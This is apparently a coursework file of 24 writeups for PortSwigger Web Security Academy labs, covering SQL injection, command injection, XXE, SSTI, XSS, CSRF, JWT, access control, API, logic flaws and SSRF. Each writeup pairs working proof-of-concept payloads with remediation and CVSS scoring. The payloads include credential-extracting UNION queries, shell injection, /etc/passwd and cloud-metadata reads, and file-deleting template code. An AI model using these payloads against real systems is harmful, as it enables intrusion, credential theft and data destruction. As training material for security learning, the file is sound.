# PortSwigger Web Security Academy — Technical Writeups

> **HOW TO USE THIS FILE**
> - Each topic has **2 writeups** (the minimum required), based on the canonical lab for that technique.
> - **You must actually solve each lab** and **insert your own screenshots** where it says `[Insert screenshot]` (Burp request/response + the "Congratulations, you solved the lab!" banner).
> - Format follows the professor's sample: Title → Description → Steps → PoC → Impact → Remediation → CVSS → Justification.
> - Lab links are included under each title so you know exactly which lab to do.

---

# TOPIC 1 — SQL INJECTION

## Writeup 1.1 — SQL Injection in Login Form Allowing Authentication Bypass
Lab: https://portswigger.net/web-security/sql-injection/lab-login-bypass

**Description**

The application is vulnerable to SQL Injection in the `username` parameter of the login form. User-supplied input is incorporated directly into a backend SQL query without proper validation or parameterization.

When a user submits the login form, the application executes:
```
SELECT * FROM users WHERE username = 'wiener' AND password = 'peter'
```
By injecting SQL syntax into the `username` parameter, an attacker can comment out the password verification and authenticate as any user without knowing their password.

**Steps to Exploit**
1. Navigate to the login page (`My account`).
2. Intercept the login request in Burp Suite.
3. Locate the `username` parameter.
4. Set `username` to: `administrator'--`
5. Enter any value in the `password` field (e.g. `x`).
6. Forward the request.
7. Observe successful login as `administrator`.

**Proof of Concept**

Payload:
```
administrator'--
```
Original Query:
```
SELECT * FROM users WHERE username = 'administrator' AND password = 'x'
```
Modified Query:
```
SELECT * FROM users WHERE username = 'administrator'--' AND password = 'x'
```
The `'` closes the username string and `--` comments out the password check.

`[Insert screenshot: Burp request + solved banner]`

**Impact**
- Complete authentication bypass without valid credentials.
- Unauthorized access to the administrator account.
- Full compromise of confidentiality and integrity of user data.
- Ability to perform privileged actions.

**Mitigation / Remediation**
1. Use parameterized queries (prepared statements).
2. Implement strict server-side input validation.
3. Apply least privilege to database accounts.
4. Use a safe ORM that separates code from data.
5. Conduct regular secure code reviews.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

**CVSS Justification**
- Attack Vector: Network — exploitable remotely via web request.
- Attack Complexity: Low — no special conditions.
- Privileges Required: None.
- User Interaction: None.
- Scope: Unchanged.
- Confidentiality: High — full admin account access.
- Integrity: High — attacker can modify data as admin.
- Availability: None.

## Writeup 1.2 — SQL Injection UNION Attack Retrieving Credentials from Other Tables
Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

**Description**

The product category filter (`category` parameter) is vulnerable to SQL Injection. Query results are reflected in the response, allowing a UNION-based attack to extract data from other tables, including the `users` table.

The application executes:
```
SELECT name, category FROM products WHERE category = 'Gifts' AND released = 1
```

**Steps to Exploit**
1. Select a category; intercept `GET /filter?category=Gifts` and send to Repeater.
2. Determine column count: `Gifts' ORDER BY 1--`, `2--`, `3--` until error (2 columns).
3. Confirm UNION: `Gifts' UNION SELECT NULL,NULL--`.
4. Extract data: `Gifts' UNION SELECT username, password FROM users--`.
5. Read usernames/passwords from the response.
6. Log in as `administrator` with the recovered password.

**Proof of Concept**

Payload:
```
' UNION SELECT username, password FROM users--
```
Modified Query:
```
SELECT name, category FROM products WHERE category = 'Gifts' UNION SELECT username, password FROM users--' AND released = 1
```

`[Insert screenshot: Repeater response with credentials + solved banner]`

**Impact**
- Disclosure of all usernames and passwords in the database.
- Full compromise of all user accounts including administrator.
- Exposure of any other sensitive stored data.

**Mitigation / Remediation**
1. Use parameterized queries.
2. Validate and allow-list category values.
3. Apply least privilege to the DB account.
4. Hash passwords with a strong, salted algorithm.
5. Regular secure code review and SAST scanning.

**CVSS Score**

CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

**CVSS Justification**
- Attack Vector: Network. Attack Complexity: Low. Privileges Required: None. User Interaction: None. Scope: Unchanged.
- Confidentiality: High — full credential disclosure. Integrity: None. Availability: None.

---

# TOPIC 2 — COMMAND INJECTION

## Writeup 2.1 — OS Command Injection in Stock Checker (Simple Case)
Lab: https://portswigger.net/web-security/os-command-injection/lab-simple

**Description**

The product stock-check feature passes user-supplied `productId` and `storeId` parameters into an OS shell command without sanitization. An attacker can inject shell metacharacters to execute arbitrary operating-system commands on the server.

The server runs something like:
```
stockreport.sh <productId> <storeId>
```

**Steps to Exploit**
1. Open a product and click "Check stock".
2. Intercept the `POST /product/stock` request and send to Repeater.
3. Inject a shell command into `storeId`: `1|whoami`.
4. Send the request.
5. Observe the output of `whoami` (the server user, e.g. `peter`) in the response.

**Proof of Concept**

Payload (storeId):
```
1|whoami
```
Resulting command:
```
stockreport.sh 381 1|whoami
```

`[Insert screenshot: Repeater response showing username + solved banner]`

**Impact**
- Arbitrary command execution on the server (RCE).
- Full server compromise: read/modify files, pivot internally, install malware.
- Complete loss of confidentiality, integrity, and availability.

**Mitigation / Remediation**
1. Avoid calling the OS shell from application code.
2. Use built-in APIs/libraries instead of shell commands.
3. If unavoidable, use strict allow-list input validation and parameterized execution (no shell interpretation).
4. Run the application with least privilege.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged.
- Confidentiality/Integrity/Availability: High — full command execution on the server.

## Writeup 2.2 — Blind OS Command Injection via Time Delays
Lab: https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays

**Description**

The feedback function passes user input into an OS command, but the output is not returned in the response (blind). Command execution can still be proven by injecting a command that causes a measurable time delay.

**Steps to Exploit**
1. Submit feedback; intercept the `POST /feedback/submit` request and send to Repeater.
2. Inject a delay command into a parameter (e.g. `email`): `email=x||ping+-c+10+127.0.0.1||`.
3. Send the request and observe the response is delayed ~10 seconds.
4. The consistent delay proves command execution.

**Proof of Concept**

Payload (email):
```
||ping -c 10 127.0.0.1||
```
(URL-encoded: `||ping+-c+10+127.0.0.1||`)

`[Insert screenshot: response time showing ~10s delay + solved banner]`

**Impact**
- Confirmed arbitrary command execution despite no visible output.
- Can be escalated to data exfiltration (out-of-band) and full RCE.

**Mitigation / Remediation**
1. Avoid OS command calls; use native APIs.
2. Strict allow-list validation of all input.
3. Parameterized command execution without shell interpretation.
4. Least-privilege service account.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. CIA all High (RCE).

---

# TOPIC 3 — XXE INJECTION

## Writeup 3.1 — XXE to Retrieve Server Files (/etc/passwd)
Lab: https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files

**Description**

The application parses XML input (stock check) and does not disable external entities. An attacker can define an external entity (XXE) that references a local file, causing the parser to embed the file's contents in the response.

**Steps to Exploit**
1. Trigger the "Check stock" feature, which sends XML; intercept and send to Repeater.
2. Add a DOCTYPE defining an external entity pointing to `/etc/passwd`.
3. Reference the entity in the `productId` value.
4. Send; the response includes the contents of `/etc/passwd`.

**Proof of Concept**

Payload:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

`[Insert screenshot: response containing /etc/passwd + solved banner]`

**Impact**
- Disclosure of arbitrary server files (config, source, credentials).
- Can be escalated to SSRF and, in some cases, RCE.

**Mitigation / Remediation**
1. Disable DTDs and external entity resolution in the XML parser.
2. Use less complex data formats (JSON) where possible.
3. Patch/upgrade XML libraries.
4. Server-side input validation.

**CVSS Score**

CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Confidentiality High (arbitrary file read); Integrity/Availability None.

## Writeup 3.2 — XXE to Perform SSRF Attacks
Lab: https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf-attacks

**Description**

The XML parser resolves external entities, allowing an attacker to make the server issue HTTP requests to internal systems (SSRF) via an external entity URL.

**Steps to Exploit**
1. Intercept the stock-check XML request; send to Repeater.
2. Define an external entity pointing to the internal metadata endpoint.
3. Reference it in `productId`.
4. Read the internal response (e.g. cloud metadata) reflected back.

**Proof of Concept**

Payload:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

`[Insert screenshot: response with internal metadata + solved banner]`

**Impact**
- Server-side request forgery to internal-only services.
- Disclosure of cloud metadata / IAM credentials.
- Internal network reconnaissance and pivoting.

**Mitigation / Remediation**
1. Disable external entities and DTD processing.
2. Network segmentation; restrict server egress.
3. Protect metadata endpoints (IMDSv2).
4. Patch XML libraries.

**CVSS Score**

CVSS v3.1 Score: 8.6 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction. Scope Changed (impacts internal systems beyond the app). Confidentiality High; Integrity/Availability None.

---

# TOPIC 4 — SSTI (SERVER-SIDE TEMPLATE INJECTION)

## Writeup 4.1 — Basic Server-Side Template Injection
Lab: https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic

**Description**

User input is embedded directly into a server-side template that is then rendered. The template engine evaluates injected expressions, allowing arbitrary code execution on the server.

**Steps to Exploit**
1. Identify a parameter reflected via a template (e.g. a product name/message).
2. Inject a mathematical probe `${7*7}` or `<%= 7*7 %>` to confirm evaluation (returns `49`).
3. Identify the engine (here ERB/Ruby).
4. Inject a command-execution payload to delete the target file.

**Proof of Concept**

Probe:
```
<%= 7*7 %>
```
Exploit (ERB):
```
<%= system("rm /home/carlos/morale.txt") %>
```

`[Insert screenshot: rendered 49 + command result + solved banner]`

**Impact**
- Remote code execution on the server.
- Full server compromise.

**Mitigation / Remediation**
1. Do not concatenate user input into templates; pass data as template variables only.
2. Use a logic-less template engine where possible.
3. Sandbox template execution.
4. Input validation.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. CIA all High (RCE).

## Writeup 4.2 — SSTI in Code Context Leading to RCE
Lab: https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-code-context

**Description**

User input (e.g. a blog comment preferred name) is placed inside a template expression. By breaking out of the existing expression, an attacker injects their own template code, leading to RCE.

**Steps to Exploit**
1. Set the user's "preferred name" to a template-breaking payload.
2. Confirm evaluation, then inject code execution (Python/Tornado context).
3. Trigger deletion of the target file.

**Proof of Concept**

Payload (Tornado/Python):
```
}}{% import os %}{{os.system("rm /home/carlos/morale.txt")
```

`[Insert screenshot: solved banner]`

**Impact**
- Remote code execution and full server compromise.

**Mitigation / Remediation**
1. Never pass user input into template code/expressions.
2. Use sandboxed/logic-less templating.
3. Input validation and least privilege.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. CIA all High (RCE).

---

# TOPIC 5 — CROSS-SITE SCRIPTING (XSS)

## Writeup 5.1 — Reflected XSS into HTML Context
Lab: https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded

**Description**

A request parameter (search term) is reflected into the HTML response without output encoding. An attacker can inject a script that executes in the victim's browser.

**Steps to Exploit**
1. Enter a search term and observe it reflected unencoded in the response.
2. Submit a script payload as the search term.
3. Observe the script executes (alert pops).

**Proof of Concept**

Payload:
```html
<script>alert(1)</script>
```

`[Insert screenshot: alert dialog + solved banner]`

**Impact**
- Execution of attacker JavaScript in victims' browsers.
- Session/cookie theft, account takeover, credential phishing, defacement.

**Mitigation / Remediation**
1. Context-aware output encoding of all user input.
2. Input validation.
3. Content Security Policy (CSP).
4. `HttpOnly` flag on session cookies.

**CVSS Score**

CVSS v3.1 Score: 6.1 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N

**CVSS Justification**
- Network, Low complexity, no privileges. User Interaction: Required (victim must view the link). Scope Changed (executes in victim browser). Confidentiality/Integrity Low; Availability None.

## Writeup 5.2 — Stored XSS into HTML Context
Lab: https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded

**Description**

A blog comment field stores user input and renders it to all visitors without encoding. Injected script is persistently executed in every viewer's browser.

**Steps to Exploit**
1. Post a comment containing a script payload.
2. Visit the blog post page.
3. Observe the stored script executes for any viewer.

**Proof of Concept**

Payload (comment):
```html
<script>alert(1)</script>
```

`[Insert screenshot: alert dialog + solved banner]`

**Impact**
- Persistent script execution affecting all users who view the page.
- Mass session theft, account takeover, wormable attacks.

**Mitigation / Remediation**
1. Context-aware output encoding on render.
2. Server-side input validation/sanitization (allow-list).
3. Content Security Policy.
4. `HttpOnly` cookies.

**CVSS Score**

CVSS v3.1 Score: 6.1 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, user interaction required, scope changed. Confidentiality/Integrity Low; Availability None. (Stored XSS often rated higher due to persistence/reach.)

---

# TOPIC 6 — CSRF (CROSS-SITE REQUEST FORGERY)

## Writeup 6.1 — CSRF with No Defenses
Lab: https://portswigger.net/web-security/csrf/lab-no-defenses

**Description**

The email-change function performs a state-changing action using only cookie-based session handling and no anti-CSRF token. An attacker can host a malicious page that submits the request using the victim's authenticated session.

**Steps to Exploit**
1. Inspect the `POST /my-account/change-email` request — no CSRF token present.
2. Build an HTML page with an auto-submitting form to that endpoint with an attacker-chosen email.
3. Host it (exploit server) and deliver to the logged-in victim.
4. The victim's browser sends the request with their session cookie; email is changed.

**Proof of Concept**
```html
<form action="https://VICTIM-LAB/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

`[Insert screenshot: exploit delivered + solved banner]`

**Impact**
- Unauthorized state changes on behalf of the victim (email takeover → account takeover via password reset).

**Mitigation / Remediation**
1. Implement anti-CSRF tokens (synchronizer token pattern).
2. Use `SameSite=Lax/Strict` cookies.
3. Require re-authentication for sensitive actions.

**CVSS Score**

CVSS v3.1 Score: 6.5 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, user interaction required, scope unchanged. Integrity High (changes account data); Confidentiality/Availability None.

## Writeup 6.2 — CSRF Where Token Validation Depends on Request Method
Lab: https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method

**Description**

The application validates the CSRF token for POST requests but not for GET. An attacker can bypass protection by submitting the request as a GET.

**Steps to Exploit**
1. Observe the change-email POST is protected by a CSRF token.
2. Convert the request to GET (move parameters into the query string); the token is no longer validated.
3. Build an exploit page issuing the GET request.

**Proof of Concept**
```html
<img src="https://VICTIM-LAB/my-account/change-email?email=attacker@evil.com">
```

`[Insert screenshot: solved banner]`

**Impact**
- CSRF protection bypass; unauthorized account changes.

**Mitigation / Remediation**
1. Validate CSRF tokens on all state-changing requests regardless of method.
2. Do not allow state changes via GET.
3. `SameSite` cookies.

**CVSS Score**

CVSS v3.1 Score: 6.5 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, user interaction required, scope unchanged. Integrity High; Confidentiality/Availability None.

---

# TOPIC 7 — AUTHENTICATION

## Writeup 7.1 — Username Enumeration via Different Responses
Lab: https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses

**Description**

The login function returns different responses for valid vs invalid usernames, allowing an attacker to enumerate valid accounts and then brute-force the password.

**Steps to Exploit**
1. Send login requests with a list of candidate usernames (Intruder).
2. Identify the username whose response differs (e.g. different error message).
3. Brute-force the password for that username.
4. Log in.

**Proof of Concept**

Observe: invalid username → "Invalid username"; valid username → "Incorrect password". The differing message reveals valid accounts.

`[Insert screenshot: differing responses + solved banner]`

**Impact**
- Enumeration of valid usernames; precursor to credential brute-force and account takeover.

**Mitigation / Remediation**
1. Return identical, generic messages for all failed logins.
2. Implement rate limiting and account lockout.
3. Multi-factor authentication.
4. Monitor for enumeration patterns.

**CVSS Score**

CVSS v3.1 Score: 5.3 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Confidentiality Low (account existence); Integrity/Availability None.

## Writeup 7.2 — Authentication Bypass via Broken Password-Reset Logic
Lab: https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic

**Description**

The password-reset process trusts a user-controlled parameter to identify the account, allowing an attacker to reset another user's password.

**Steps to Exploit**
1. Initiate a password reset for your own account; intercept the reset submission.
2. Note a `username` (or token) parameter that identifies the target account.
3. Change that parameter to `carlos` and set a new password.
4. Log in as `carlos`.

**Proof of Concept**

Modify the reset request body:
```
...&username=carlos&new-password-1=hacked&new-password-2=hacked
```

`[Insert screenshot: solved banner]`

**Impact**
- Full account takeover of arbitrary users.

**Mitigation / Remediation**
1. Tie reset tokens to the account server-side; never trust client-supplied identity.
2. Use single-use, expiring, unguessable tokens.
3. Invalidate tokens after use.

**CVSS Score**

CVSS v3.1 Score: 8.1 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Confidentiality/Integrity High (account takeover); Availability None.

---

# TOPIC 8 — JWT (JSON WEB TOKENS)

## Writeup 8.1 — JWT Authentication Bypass via Unverified Signature
Lab: https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature

**Description**

The application does not verify the JWT signature. An attacker can modify token claims (e.g. `sub`) to impersonate another user, including an administrator.

**Steps to Exploit**
1. Log in as a normal user and capture the JWT (session cookie).
2. Decode the token; change the `sub` claim to `administrator`.
3. Re-sign is unnecessary (signature not verified); send the modified token.
4. Access the admin panel.

**Proof of Concept**

Modify JWT payload:
```json
{ "sub": "administrator" }
```
(Use Burp JWT Editor / Decoder; leave signature unchanged.)

`[Insert screenshot: admin access + solved banner]`

**Impact**
- Full authentication/authorization bypass; administrator impersonation.

**Mitigation / Remediation**
1. Always verify the JWT signature server-side.
2. Use a vetted JWT library with a strong secret/key.
3. Reject `alg: none` and unexpected algorithms.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Confidentiality/Integrity High (admin takeover); Availability None.

## Writeup 8.2 — JWT Authentication Bypass via Flawed Signature Verification (none algorithm)
Lab: https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification

**Description**

The server accepts JWTs signed with the `none` algorithm, meaning unsigned tokens are trusted. An attacker can forge an admin token with no valid signature.

**Steps to Exploit**
1. Capture your JWT.
2. Change the header `alg` to `none` and set `sub` to `administrator`.
3. Remove the signature (keep the trailing dot).
4. Send the forged token; access the admin panel.

**Proof of Concept**

Header:
```json
{ "alg": "none" }
```
Payload:
```json
{ "sub": "administrator" }
```
Token form: `base64(header).base64(payload).` (empty signature)

`[Insert screenshot: solved banner]`

**Impact**
- Token forgery; full authentication bypass and admin impersonation.

**Mitigation / Remediation**
1. Explicitly reject `none` and only allow expected algorithms.
2. Always verify signatures with a strong key.
3. Use a maintained JWT library.

**CVSS Score**

CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. CIA: Confidentiality/Integrity High; Availability None.

---

# TOPIC 9 — AUTHORIZATION / ACCESS CONTROL

## Writeup 9.1 — Unprotected Admin Functionality
Lab: https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality

**Description**

Administrative functionality is not protected by access controls and is reachable by any user who knows or discovers the URL (often disclosed in `robots.txt`).

**Steps to Exploit**
1. Request `/robots.txt` and find the admin path (e.g. `/administrator-panel`).
2. Browse directly to that path as an unauthenticated/normal user.
3. Use the admin function (e.g. delete user `carlos`).

**Proof of Concept**
```
GET /administrator-panel
```

`[Insert screenshot: admin panel access + solved banner]`

**Impact**
- Unauthorized administrative actions by any user; full integrity compromise.

**Mitigation / Remediation**
1. Enforce server-side authorization on every sensitive function.
2. Deny by default; verify role/permission per request.
3. Do not rely on hidden URLs (security by obscurity).

**CVSS Score**

CVSS v3.1 Score: 8.2 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Integrity High (admin actions); Confidentiality Low; Availability None.

## Writeup 9.2 — IDOR: User ID Controlled by Request Parameter
Lab: https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter

**Description**

The account page selects which user's data to show based on a user-controlled `id` parameter without verifying ownership (Insecure Direct Object Reference), allowing access to other users' data.

**Steps to Exploit**
1. Log in and view your account page: `/my-account?id=wiener`.
2. Change the `id` parameter to another user: `/my-account?id=carlos`.
3. Retrieve the victim's data (e.g. API key).

**Proof of Concept**
```
GET /my-account?id=carlos
```

`[Insert screenshot: victim data + solved banner]`

**Impact**
- Horizontal privilege escalation; disclosure of other users' sensitive data.

**Mitigation / Remediation**
1. Enforce object-level authorization (verify the resource belongs to the session user).
2. Use unpredictable identifiers (not a substitute for authorization).
3. Deny by default.

**CVSS Score**

CVSS v3.1 Score: 6.5 (Medium)
Vector: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N

**CVSS Justification**
- Network, Low complexity, Privileges Required Low (must be a logged-in user), no interaction, scope unchanged. Confidentiality High; Integrity/Availability None.

---

# TOPIC 10 — API TESTING

## Writeup 10.1 — Exploiting an API Endpoint Using Documentation
Lab: https://portswigger.net/web-security/api-testing/lab-exploiting-api-endpoint-using-documentation

**Description**

The application exposes API documentation that reveals undocumented/privileged endpoints and methods, allowing an attacker to invoke sensitive operations (e.g. deleting a user).

**Steps to Exploit**
1. Explore the API; discover the documentation endpoint (e.g. `/api`).
2. Identify the user-management endpoint and supported methods (e.g. `DELETE /api/user/{username}`).
3. Issue the privileged request against the target user.

**Proof of Concept**
```
DELETE /api/user/carlos
```

`[Insert screenshot: solved banner]`

**Impact**
- Unauthorized privileged API actions; data destruction/modification.

**Mitigation / Remediation**
1. Do not expose internal API documentation in production.
2. Enforce authentication/authorization on every endpoint and method.
3. Restrict HTTP methods to those required.

**CVSS Score**

CVSS v3.1 Score: 8.1 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Integrity/Availability High (delete users); Confidentiality None.

## Writeup 10.2 — Mass Assignment Vulnerability
Lab: https://portswigger.net/web-security/api-testing/lab-exploiting-mass-assignment-vulnerability

**Description**

An API binds request JSON fields directly to internal object properties (mass assignment). By adding hidden/privileged fields, an attacker can manipulate values they should not control (e.g. price or discount).

**Steps to Exploit**
1. Inspect the order/checkout API request and response to discover hidden fields (e.g. `chosen_discount`).
2. Add the privileged field to the request body with an attacker-chosen value.
3. Submit to gain an unauthorized benefit (e.g. large discount).

**Proof of Concept**
```json
{ "chosen_products": [...], "chosen_discount": { "percentage": 100 } }
```

`[Insert screenshot: solved banner]`

**Impact**
- Manipulation of sensitive server-side fields; financial loss / integrity violation.

**Mitigation / Remediation**
1. Use explicit allow-lists for bindable fields (DTOs).
2. Never bind request data directly to domain objects.
3. Validate business-critical values server-side.

**CVSS Score**

CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Integrity High; Confidentiality/Availability None.

---

# TOPIC 11 — BUSINESS LOGIC VULNERABILITIES

## Writeup 11.1 — Excessive Trust in Client-Side Controls
Lab: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-excessive-trust-in-client-side-controls

**Description**

The application trusts a client-supplied price value during checkout, allowing an attacker to alter the price of an item before purchase.

**Steps to Exploit**
1. Add an item to the cart; intercept the add-to-cart/checkout request.
2. Modify the `price` parameter to an arbitrarily low value.
3. Complete the purchase at the manipulated price.

**Proof of Concept**
```
productId=1&redir=PRODUCT&quantity=1&price=0
```

`[Insert screenshot: order placed at altered price + solved banner]`

**Impact**
- Financial loss; purchase of goods below intended price.

**Mitigation / Remediation**
1. Never trust client-supplied prices; recompute server-side from authoritative data.
2. Validate all business-critical values on the server.

**CVSS Score**

CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Integrity High (financial manipulation); Confidentiality/Availability None.

## Writeup 11.2 — High-Level Logic Vulnerability (Negative/Excess Quantity)
Lab: https://portswigger.net/web-security/logic-flaws/examples/lab-high-level

**Description**

The cart does not properly validate item quantities, allowing manipulation (e.g. negative quantities) to reduce the total below the intended price.

**Steps to Exploit**
1. Intercept the add-to-cart request.
2. Modify `quantity` to a negative or crafted value to offset the total.
3. Adjust the order so the total falls within an allowed/affordable range.
4. Place the order.

**Proof of Concept**
```
productId=1&quantity=-X   (combined with another item to reach a valid low total)
```

`[Insert screenshot: solved banner]`

**Impact**
- Financial loss through manipulated order totals.

**Mitigation / Remediation**
1. Validate quantity bounds server-side (reject negatives, enforce limits).
2. Recompute and sanity-check totals server-side.
3. Define and enforce business rules explicitly.

**CVSS Score**

CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction, scope unchanged. Integrity High; Confidentiality/Availability None.

---

# TOPIC 12 — SSRF (SERVER-SIDE REQUEST FORGERY)

## Writeup 12.1 — Basic SSRF Against the Local Server
Lab: https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost

**Description**

The stock-check feature fetches a URL supplied by the client. An attacker can change the URL to an internal address, causing the server to request internal-only resources (e.g. the admin interface on localhost).

**Steps to Exploit**
1. Intercept the stock-check request containing a `stockApi` URL.
2. Replace it with `http://localhost/admin`.
3. The server returns the internal admin page; invoke admin actions (delete user).

**Proof of Concept**
```
stockApi=http://localhost/admin/delete?username=carlos
```

`[Insert screenshot: admin response + solved banner]`

**Impact**
- Access to internal-only services; unauthorized admin actions.

**Mitigation / Remediation**
1. Allow-list permitted hosts/URLs for server-side fetches.
2. Block requests to internal/loopback/metadata ranges.
3. Do not accept full URLs from clients where avoidable.

**CVSS Score**

CVSS v3.1 Score: 8.6 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction. Scope Changed (reaches internal systems). Confidentiality High; Integrity Low; Availability None.

## Writeup 12.2 — SSRF Against Another Back-End System
Lab: https://portswigger.net/web-security/ssrf/lab-ssrf-against-backend-system

**Description**

The server-side URL fetch can be pointed at internal back-end hosts. By scanning an internal IP range, an attacker locates an admin interface on another host and performs privileged actions.

**Steps to Exploit**
1. Intercept the stock-check request; send to Intruder.
2. Brute-force the last octet of an internal range (e.g. `http://192.168.0.§X§:8080/admin`).
3. Identify the host returning the admin interface (different status/length).
4. Issue the admin action against that host.

**Proof of Concept**
```
stockApi=http://192.168.0.X:8080/admin/delete?username=carlos
```

`[Insert screenshot: solved banner]`

**Impact**
- Internal network reconnaissance and unauthorized actions on back-end systems.

**Mitigation / Remediation**
1. Allow-list outbound destinations; deny internal ranges.
2. Network segmentation and egress filtering.
3. Require authentication on internal services.

**CVSS Score**

CVSS v3.1 Score: 8.6 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N

**CVSS Justification**
- Network, Low complexity, no privileges, no interaction. Scope Changed. Confidentiality High; Integrity Low; Availability None.

---

*End of writeups. Remember: solve each lab, then insert your own screenshots where marked. Total: 24 writeups across 12 topics.*
